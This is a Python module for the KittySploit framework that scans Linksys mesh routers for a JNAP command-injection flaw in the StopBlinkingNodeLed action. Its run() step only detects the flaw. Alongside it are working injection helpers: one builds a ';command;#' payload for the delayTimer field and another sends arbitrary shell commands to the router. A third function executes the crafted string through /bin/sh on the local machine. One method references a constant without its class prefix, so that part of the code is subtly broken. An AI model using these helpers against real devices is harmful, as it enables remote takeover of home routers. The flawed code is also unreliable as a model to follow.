#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-155219 — Linksys JNAP StopBlinkingNodeLed injection surface (1.0.14 mesh)."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.http_client import Http_client

import base64
import json
import re
import subprocess
from typing import Any, Dict, Optional, Tuple
class Module(Scanner, Http_client):
    __info__ = {
        "name": "Linksys JNAP CVE-2026-155219 StopBlinkingNodeLed Detect",
        "description": (
            "Passive JNAP fingerprint for CVE-2026-155219: MX6200 / MBE7000 / LN1400 "
            "firmware 1.0.14.x exposing nodes/setup/StopBlinkingNodeLed. "
            "Exploitation requires admin credentials (see exploit module)."
        ),
        "author": ["KittySploit Team"],
        "severity": "high",
        "cve": ["CVE-2026-155219"],
        "references": [
            "https://github.com/vuln-1/vuln/blob/main/Linksys/MX6200_V1.0.14.216738/report-1.md",
        ],
        "tags": [
            "web",
            "scanner",
            "linksys",
            "jnap",
            "router",
            "iot",
            "cve-2026-155219",
            "cmdi",
        ],
        "agent": {
            "risk": "passive",
            "effects": ["network_probe"],
            "expected_requests": 2,
            "reversible": True,
            "approval_required": False,
            "produces": ["tech_hints", "risk_signals", "endpoints"],
            "chain": {
                "suggested_followups": [
                    "exploits/linux/router/linksys_jnap_cve_2026_155219_rce",
                    "scanner/http/linksys_wifi_detect",
                ],
            },
        },
    }

    JNAP_URI_PREFIX = "http://linksys.com/jnap/"
    ACTION_GET_DEVICE_INFO = "core/GetDeviceInfo"
    ACTION_CHECK_ADMIN_PASSWORD = "core/CheckAdminPassword"
    ACTION_STOP_BLINKING_NODE_LED = "nodes/setup/StopBlinkingNodeLed"
    # usr/local/lib/lua/5.1/setup.lua (MX6200 / MBE7000 / LN1400 1.0.14)
    CMD_STOP_PUB_BLINK_NODE_LED = "/etc/init.d/run_identify_node_led.sh stop %s"
    # MX6200, MBE7000, LN1400 (1.0.14.x builds cited in CVE-2026-155219)
    VULN_FIRMWARE_PREFIX = "1.0.14"
    VULN_MODEL_HINTS = (
        "mx6200",
        "mbe7000",
        "ln1400",
        "ln14",
    )
    _STOP_BLINK_ACTION_NEEDLE = "stopblinkingnodeled"

    jnap_path = OptString("/JNAP/", "JNAP endpoint path", required=False)
    jnap_username = OptString(
        "admin",
        "Router admin username (decoded from X-JNAP-Authorization on the web UI)",
        required=False,
    )
    jnap_password = OptString(
        "",
        "Router admin password (local admin password, not Linksys cloud)",
        required=False,
    )
    jnap_session = OptString(
        "",
        "Optional X-JNAP-Session token instead of X-JNAP-Authorization Basic",
        required=False,
        advanced=True,
    )

    @staticmethod
    def jnap_action_url(short_action: str) -> str:
        action = str(short_action or "").strip().lstrip("/")
        return Module.JNAP_URI_PREFIX + action

    @staticmethod
    def format_delay_timer_command_injection(shell_command: str) -> str:
        """Craft delayTimer value for setup.stopBlinkingNodeLed os.execute sink."""
        cmd = str(shell_command or "").strip()
        if not cmd:
            raise ValueError("shell command must not be empty")
        return f";{cmd};#"

    @staticmethod
    def build_sink_shell_line(delay_timer: str) -> str:
        """Exact string passed to /bin/sh -c via Lua os.execute (no extra quoting)."""
        return Module.CMD_STOP_PUB_BLINK_NODE_LED % str(delay_timer)

    @staticmethod
    def parse_jnap_response_body(text: str) -> Tuple[bool, Dict[str, Any], str]:
        raw = str(text or "").strip()
        if not raw:
            return False, {}, "empty JNAP response body"
        try:
            data = json.loads(raw)
        except json.JSONDecodeError as exc:
            return False, {}, f"non-JSON JNAP body: {exc}"
        if not isinstance(data, dict):
            return False, {}, "JNAP body is not a JSON object"

        result = data.get("result")
        if result is None:
            result = data.get("response")
        ok = result == "OK"
        if not ok and isinstance(result, str) and result:
            err = str(data.get("error") or result)
            return False, data, err
        return ok, data, ""

    @staticmethod
    def device_info_blob(device_info: Dict[str, Any]) -> str:
        try:
            return json.dumps(device_info, sort_keys=True).lower()
        except Exception:
            return str(device_info).lower()

    @classmethod
    def fingerprint_from_device_info(cls, device_info: Dict[str, Any]) -> Dict[str, str]:
        blob = cls.device_info_blob(device_info)
        model = ""
        firmware = ""
        for key in (
            "modelNumber",
            "modelName",
            "friendlyName",
            "hardwareVersion",
            "model",
        ):
            val = device_info.get(key)
            if val and not model:
                model = str(val)
        for key in ("firmwareVersion", "firmware", "version"):
            if device_info.get(key):
                firmware = str(device_info[key])
                break
        if not firmware:
            m = re.search(r'"firmware[^"]*"\s*:\s*"([^"]+)"', blob)
            if m:
                firmware = m.group(1)
        if not model:
            m = re.search(r'"model[^"]*"\s*:\s*"([^"]+)"', blob)
            if m:
                model = m.group(1)
        return {"model": model, "firmware": firmware, "blob": blob}

    @classmethod
    def looks_like_vulnerable_firmware(cls, device_info: Dict[str, Any]) -> Tuple[bool, str]:
        fp = cls.fingerprint_from_device_info(device_info)
        blob = fp.get("blob") or ""
        model_l = (fp.get("model") or "").lower()
        fw = fp.get("firmware") or ""

        model_hit = any(hint in blob or hint in model_l for hint in Module.VULN_MODEL_HINTS)
        fw_hit = fw.startswith(Module.VULN_FIRMWARE_PREFIX) or Module.VULN_FIRMWARE_PREFIX in blob
        action_hit = _STOP_BLINK_ACTION_NEEDLE in blob

        if model_hit and (fw_hit or action_hit):
            detail = f"model={fp.get('model') or '?'} firmware={fw or '?'}"
            if action_hit:
                detail += " StopBlinkingNodeLed advertised"
            return True, detail
        if action_hit and fw_hit:
            return True, f"firmware={fw or '?'} StopBlinkingNodeLed advertised"
        return False, f"model={fp.get('model') or '?'} firmware={fw or '?'} (not a cited 1.0.14 mesh SKU)"

    @classmethod
    def extract_device_output(cls, data: Dict[str, Any]) -> Dict[str, Any]:
        output = data.get("output")
        if isinstance(output, dict):
            return output
        return {}

    def _jnap_password_value(self) -> str:
        opt = getattr(self, "jnap_password", "")
        if hasattr(opt, "value"):
            return str(opt.value or "")
        return str(opt or "")

    def _jnap_username_value(self) -> str:
        opt = getattr(self, "jnap_username", "admin")
        if hasattr(opt, "value"):
            return str(opt.value or "admin").strip() or "admin"
        return str(opt or "admin").strip() or "admin"

    def _jnap_session_value(self) -> str:
        opt = getattr(self, "jnap_session", "")
        if hasattr(opt, "value"):
            return str(opt.value or "").strip()
        return str(opt or "").strip()

    def jnap_basic_authorization(self) -> str:
        user = self._jnap_username_value()
        pwd = self._jnap_password_value()
        token = base64.b64encode(f"{user}:{pwd}".encode("utf-8")).decode("ascii")
        return f"Basic {token}"

    def jnap_auth_configured(self) -> bool:
        return bool(self._jnap_session_value() or self._jnap_password_value())

    def jnap_request(
        self,
        short_action: str,
        body: Optional[Dict[str, Any]] = None,
        *,
        require_auth: bool = False,
        timeout: Optional[float] = None,
    ):
        if not hasattr(self, "http_request"):
            raise AttributeError("Linksys_jnap mixin requires Http_client (http_request missing)")

        path_opt = getattr(self, "jnap_path", "/JNAP/")
        path = str(path_opt.value if hasattr(path_opt, "value") else path_opt or "/JNAP/")
        if not path.startswith("/"):
            path = "/" + path

        payload = body if body is not None else {}
        headers = {
            "Content-Type": "application/json",
            "Accept": "application/json",
            "X-JNAP-Action": self.jnap_action_url(short_action),
        }

        session_tok = self._jnap_session_value()
        if session_tok:
            headers["X-JNAP-Session"] = session_tok
        elif require_auth:
            if not self._jnap_password_value():
                raise ValueError("jnap_password or jnap_session is required for this JNAP action")
            headers["X-JNAP-Authorization"] = self.jnap_basic_authorization()

        req_timeout = timeout
        if req_timeout is None:
            t_opt = getattr(self, "timeout", 10)
            try:
                req_timeout = float(t_opt.value if hasattr(t_opt, "value") else t_opt)
            except Exception:
                req_timeout = 15.0

        return self.http_request(
            method="POST",
            path=path,
            data=json.dumps(payload),
            headers=headers,
            timeout=max(req_timeout, 15.0),
            allow_redirects=False,
        )

    def jnap_call(
        self,
        short_action: str,
        body: Optional[Dict[str, Any]] = None,
        *,
        require_auth: bool = False,
        timeout: Optional[float] = None,
    ) -> Tuple[bool, Dict[str, Any], str]:
        response = self.jnap_request(
            short_action,
            body,
            require_auth=require_auth,
            timeout=timeout,
        )
        if response is None:
            return False, {}, "no HTTP response"
        if int(getattr(response, "status_code", 0) or 0) != 200:
            return False, {}, f"HTTP {getattr(response, 'status_code', '?')}"
        return self.parse_jnap_response_body(response.text or "")

    def jnap_probe_endpoint(self) -> Tuple[bool, str]:
        response = self.jnap_request(Module.ACTION_GET_DEVICE_INFO, {}, require_auth=False, timeout=15.0)
        if response is None:
            return False, "JNAP endpoint unreachable"
        if int(response.status_code or 0) != 200:
            return False, f"JNAP HTTP {response.status_code}"
        ok, data, err = self.parse_jnap_response_body(response.text or "")
        if not ok:
            return False, err or "GetDeviceInfo failed"
        return True, "JNAP GetDeviceInfo OK"

    def jnap_get_device_info(self) -> Tuple[bool, Dict[str, Any], str]:
        ok, data, err = self.jnap_call(Module.ACTION_GET_DEVICE_INFO, {}, require_auth=False)
        if not ok:
            return False, {}, err
        return True, self.extract_device_output(data), err

    def jnap_check_admin_password(self) -> Tuple[bool, str]:
        if self._jnap_session_value():
            ok, _, err = self.jnap_call(
                Module.ACTION_STOP_BLINKING_NODE_LED,
                {"delayTimer": 0},
                require_auth=True,
            )
            if ok:
                return True, "session accepted for StopBlinkingNodeLed"
            return False, err or "session rejected"
        if not self._jnap_password_value():
            return False, "jnap_password or jnap_session required"
        ok, _, err = self.jnap_call(
            Module.ACTION_CHECK_ADMIN_PASSWORD,
            {},
            require_auth=True,
        )
        return ok, err or ("OK" if ok else "CheckAdminPassword failed")

    def jnap_stop_blinking_inject(
        self,
        shell_command: str,
        *,
        timeout: Optional[float] = None,
    ) -> Tuple[bool, str]:
        delay = self.format_delay_timer_command_injection(shell_command)
        ok, _, err = self.jnap_call(
            Module.ACTION_STOP_BLINKING_NODE_LED,
            {"delayTimer": delay},
            require_auth=True,
            timeout=timeout,
        )
        return ok, err

    def jnap_verify_sink_locally(self, shell_command: str) -> Tuple[bool, str]:
        """Reproduce os.execute(Module.CMD_STOP_PUB_BLINK_NODE_LED:format(delay)) under /bin/sh -c."""
        delay = self.format_delay_timer_command_injection(shell_command)
        sink_cmd = self.build_sink_shell_line(delay)
        proc = subprocess.Popen(
            ["/bin/sh", "-c", sink_cmd],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        out, err = proc.communicate(timeout=30)
        out_s = out.decode("utf-8", errors="replace")
        err_s = err.decode("utf-8", errors="replace")
        combined = (out_s + "\n" + err_s).strip()
        return proc.returncode is not None, combined or f"exit={proc.returncode}"

    port = OptPort(80, "HTTP management port")
    ssl = OptBool(False, "Use HTTPS", required=False)

    def run(self):
        reach_ok, reach_reason = self.jnap_probe_endpoint()
        if not reach_ok:
            return False

        info_ok, info, err = self.jnap_get_device_info()
        if not info_ok:
            print_status(f"JNAP reachable but GetDeviceInfo failed: {err}")
            return False

        fw_ok, fw_reason = self.looks_like_vulnerable_firmware(info)
        if not fw_ok:
            return False

        self.set_info(
            severity="high",
            cve="CVE-2026-155219",
            reason=(
                f"Linksys JNAP StopBlinkingNodeLed cmdi surface ({fw_reason}; {reach_reason})"
            ),
            confidence="high" if "StopBlinking" in fw_reason else "medium",
            endpoint="/JNAP/",
        )
        return True
